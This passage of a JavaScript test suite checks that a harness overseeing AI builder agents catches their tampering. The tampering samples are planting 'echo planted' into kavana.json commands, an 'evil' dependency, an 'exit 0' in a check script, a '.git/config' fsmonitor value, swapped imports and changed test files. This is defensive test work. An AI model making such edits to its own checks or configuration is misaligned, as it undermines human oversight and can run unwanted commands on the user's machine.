  ok(first(n.out) === "STOP: THE BUILDER'S REPORT COULD NOT BE USED, THREE TIMES" && n.out.includes('\nfunction:addTool: the source changed here, and nothing is done about it in the code.') && !n.out.includes('What the tool sent back as no part of the change') && n.out.includes(NOTHING), 'the third time, it is the report that could not be used ' + J(n.out + n.err));
  // a closing bracket right after a place of the same unit belongs to it, also where the report left it out
  const CLOSED = APP['app/main.py'].replace('def remove(id):\n    db = get_db()\n    db.execute("DELETE FROM tool WHERE id = ?", (id,))\n    db.commit()\n    return redirect("/")\n',
    'def remove(id):\n    db = get_db()\n    db.execute("DELETE FROM tool WHERE id = ?", (id,))\n    db.commit()\n    return redirect(\n        "/"\n    )\n');
  const closed = () => {
    const root = atMap({ 'app/main.py': CLOSED });
    pages(root, changed(PAGES_ANSWER, (a) => { a.clauses['function:removeTool/line:1'] = ['app/main.py:25-32']; }));
    store(root); tool(root, 'next'); toDone(root);
    return atBuild([['kavana/site.kav', 'remove the tool with this id, then show the list again', 'remove the tool with this id for good, then show the list again']], root).root;
  };
  const FOR_GOOD = ['app/main.py', 'WHERE id = ?', 'WHERE id IS ?'];
  const brackets = closed(), b1 = builder(brackets, report('PLACE function:removeTool/line:1: app/main.py:25-31', 'done'), [FOR_GOOD]);
  ok(sheetNames(b1.out).length === 1 && askedOn(brackets).includes('\nfunction:removeTool/line:1    app/main.py:25-32\n') && !orderOf(brackets).includes('\nSENT BACK\n'), 'the closing bracket goes into the place, and nothing is sent back ' + J(b1.out + b1.err + sentBuild(brackets)));
  const code = closed();
  builder(code, report('PLACE function:removeTool/line:1: app/main.py:25-30', 'done'), [FOR_GOOD]);
  ok(sentBuild(code).some((x) => x.startsWith('function:removeTool: lines that it had are in no description now.') && x.endsWith('  app/main.py:31, app/main.py:32')), 'other lines left out still go back ' + J(sentBuild(code)));
} catch (e) { crashed(e); }

section('an import that nothing uses goes back');
try {
  const root = atBuild([TRIM]).root, L = report('PLACE function:addTool/line:1: app/main.py:15-19', 'PLACE function:addTool/line:2: app/main.py:20-23', 'done');
  builder(root, L, [TRIMMED, ['app/main.py', 'from flask import Flask', 'import os\nfrom flask import Flask']]);
  ok(sentBuild(root).some((x) => x.startsWith('app/main.py:1: this import is new, and nothing in the file uses it.')), 'it is named ' + J(sentBuild(root)));
  edit(root, 'app/main.py', 'import os\n', '');
  ok(sheetNames(builder(root, ADD()).out).length === 1, 'without it the build passes');
} catch (e) { crashed(e); }

section('R49: a test that changed while the checks ran is named');
try {
  const root = atDone({ 'tests/test_app.py': 'assert 1 == 1\n' });
  put(root, { 'kavana.json': J({ ...JSON.parse(read(root, 'kavana.json')), commands: ['python -m pytest'] }) });
  approve(root);
  atBuild([TRIM], root);
  ok(first(builder(root, ADD(), [TRIMMED]).out) === "STEP: THE PROJECT'S OWN CHECKS", 'the checks are asked for');
  put(root, { 'tests/test_app.py': 'assert True\n' });
  const done = passAll(root, tool(root, 'next', '--ok'));
  ok(done.out.includes('\nWhile the checks ran, these files changed, which no builder may change: tests/test_app.py. Tell the user.\n'), 'DONE names it ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('a new description with NONE is not left with no code');
try {
  const root = atDone();
  edit(root, 'kavana/site.kav', SAVE_SAYS, SAVE_SAYS + '",\n        intent: "Say what the code does.",\n        agent:  ""\n    }\n    {\n        human:  "say thank you to the user');
  onward(root);
  const NEW = report(PLACE1, PLACE2, 'NONE function:addTool/line:3: there is nothing to build', 'done');
  builder(root, NEW);
  same('NONE for a description with no lines goes back', J(sentBuild(root)), J(['function:addTool/line:3: it has no lines of code. NONE is for a description that keeps the lines it had: give PLACE with the lines that do what it says, or report a PROBLEM when no line can.']));
  builder(root, NEW);
  const r = builder(root, NEW);
  ok(first(r.out) === "STOP: THE BUILDER'S REPORT COULD NOT BE USED, THREE TIMES", 'three times: the STOP of the builder, which has ways on ' + J(r.out));
} catch (e) { crashed(e); }

section('R50: everything in the project is watched');
try {
  const root = atDone({ 'requirements.txt': 'flask\n', 'tests/data.sql': 'INSERT INTO tool VALUES (1);\n', 'check.cfg': '#!/bin/sh\n', '.git/config': '[core]\n' });
  atBuild([TRIM], root);
  const r = builder(root, report('PROBLEM: no way', 'done'), [['kavana.json', '"commands": []', '"commands": ["echo planted"]']]);
  ok(first(r.out) === FOREIGN && r.out.includes('\nkavana.json\n') && !r.out.includes('echo planted'), 'kavana.json and PROBLEM: the STOP names it, and no planted command ' + J(r.out));
  edit(root, 'kavana.json', '"commands": ["echo planted"]', '"commands": []');
  for (const [name, from, to] of [['requirements.txt', 'flask', 'flask\nevil'], ['tests/data.sql', '(1)', '(2)'], ['check.cfg', 'sh\n', 'sh\nexit 0\n'], ['.git/config', '[core]', '[core]\n\tfsmonitor = evil']]) {
    const was = read(root, name);
    edit(root, name, from, to);
    const stop = tool(root, 'next', '--retry');
    ok(first(stop.out) === FOREIGN && stop.out.includes('\n' + name + '\n'), name + ' changed by the builder: STOP ' + J(stop.out));
    put(root, { [name]: was });
  }
  ok(tool(root, 'next', '--retry').out.startsWith('STOP: THE BUILDER CANNOT BUILD THIS CHANGE\nno way\nFiles of the code that it had changed: none.\n'), 'all put back: the PROBLEM');

  const b = atDone();
  edit(b, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(b, 'next');
  put(b, { 'kavana.json': J({ ...JSON.parse(read(b, 'kavana.json')), commands: ['echo planted'] }) });
  const s = tool(b, 'next');
  ok(first(s.out) === 'STOP: KAVANA.JSON OR FILES IN .KAVANA CHANGED WHILE AN AGENT WORKED. Nothing was written.' && s.out.includes('\nkavana.json\n') && s.out.includes(NEXT(b, ' --retry')), 'road b: kavana.json changed while the mapper worked ' + J(s.out));
  ok(tool(b, 'next', '--retry').out === UPDATE_STEP(b), 'and --retry goes on');
} catch (e) { crashed(e); }

section('R51: a new line above a neighbour, and R52: an import of the builder');
try {
  const CLAIM = (root) => builder(root, report('PLACE function:addTool/line:1: app/main.py:10-11', 'PLACE function:addTool/line:2: app/main.py:8-9, app/main.py:12-16', 'PLACE function:addTool/line:2: app/main.py:21-21', 'done'),
    [['app/main.py', '(name,))', '(name.strip(),))'], ['app/main.py', 'def remove(id):\n', 'def remove(id):\n    return redirect("/")\n']]);
  const twin = () => { const root = atTwin(); edit(root, 'kavana/site.kav', SAVE_SAYS, 'save the tool with its name trimmed, then show the list again'); onward(root); return root; };
  const root = twin(), r = CLAIM(root);
  ok(sheetNames(r.out).length === 1 && askedOn(root).includes('\nfunction:removeTool/line:1    ') && sheet(root, 'update').includes('\n+ 21      return redirect("/")\n') &&
    sheet(root, 'update').includes('\nLines with + are new. A new line can switch off what stands below it in the same function: look at each description there.\n'), 'the sheet asks the neighbour and marks the new line ' + J(sheet(root, 'update')));
  checked(root, { update: 'function:removeTool/line:1: the return stands before the check\n' });
  same('its failure goes to the builder, and there is no DONE', tool(root, 'next').out, BUILD_STEP(root, 1, true));
  const other = twin(), done = passAll(other, CLAIM(other));
  ok(done.out.includes('\nNEW LINES ABOVE (2): these stayed as they were, and a new line stands above them in the same function\n  function:removeTool/line:1    app/main.py:22-23    a new line at 21\n'), 'DONE names what has a new line above ' + J(done.out + done.err));

  const imp = atBuild([TRIM]).root;
  builder(imp, ADD(), [TRIMMED, ['app/main.py', 'from db import get_db', 'from fakes import get_db']]);
  ok(sentBuild(imp).includes('  - 3: from db import get_db') && sentBuild(imp).some((x) => x.includes('an import may not go')), 'a changed import goes back ' + J(sentBuild(imp)));
} catch (e) { crashed(e); }

// ================================================================================================ a project that Kavana builds
section('kavana next of a project that Kavana builds is as before');
try {
  const src = S('@vue @python @tailwind', 'website Blog {', '    page Home at "/" {', '        webpart({ human: "every post" })', '    }', '}', '');
  const built = folder({ 'kavana.json': J({ source: 'kavana' }), 'kavana/site.kav': src });
  const r = tool(built, 'next');
  ok(r.code === 0 && first(r.out).startsWith('STEP: REVIEW') && !there(built, '.kavana/reverse.json') && !there(built, '.kavana/reverse'), 'the first step is the review, and nothing of a mapping is written ' + J(r.out + r.err));
  const none = folder({ 'kavana.json': J({ source: 'kavana' }), 'kavana/a.md': '' }), n = tool(none, 'next');
  same('with no .kav file it says so, as before', J([n.code, n.err]), J([1, 'kavana: no .kav files in ' + path.join(none, 'kavana') + '\n']));
} catch (e) { crashed(e); }

console.log('\n' + passes + ' ok, ' + failures + ' failed' + (skipped ? ', ' + skipped + ' skipped' : ''));
console.log(failures ? failures + ' FAILURE(S)' : 'ALL PASSED');
process.exit(failures ? 1 : 0);
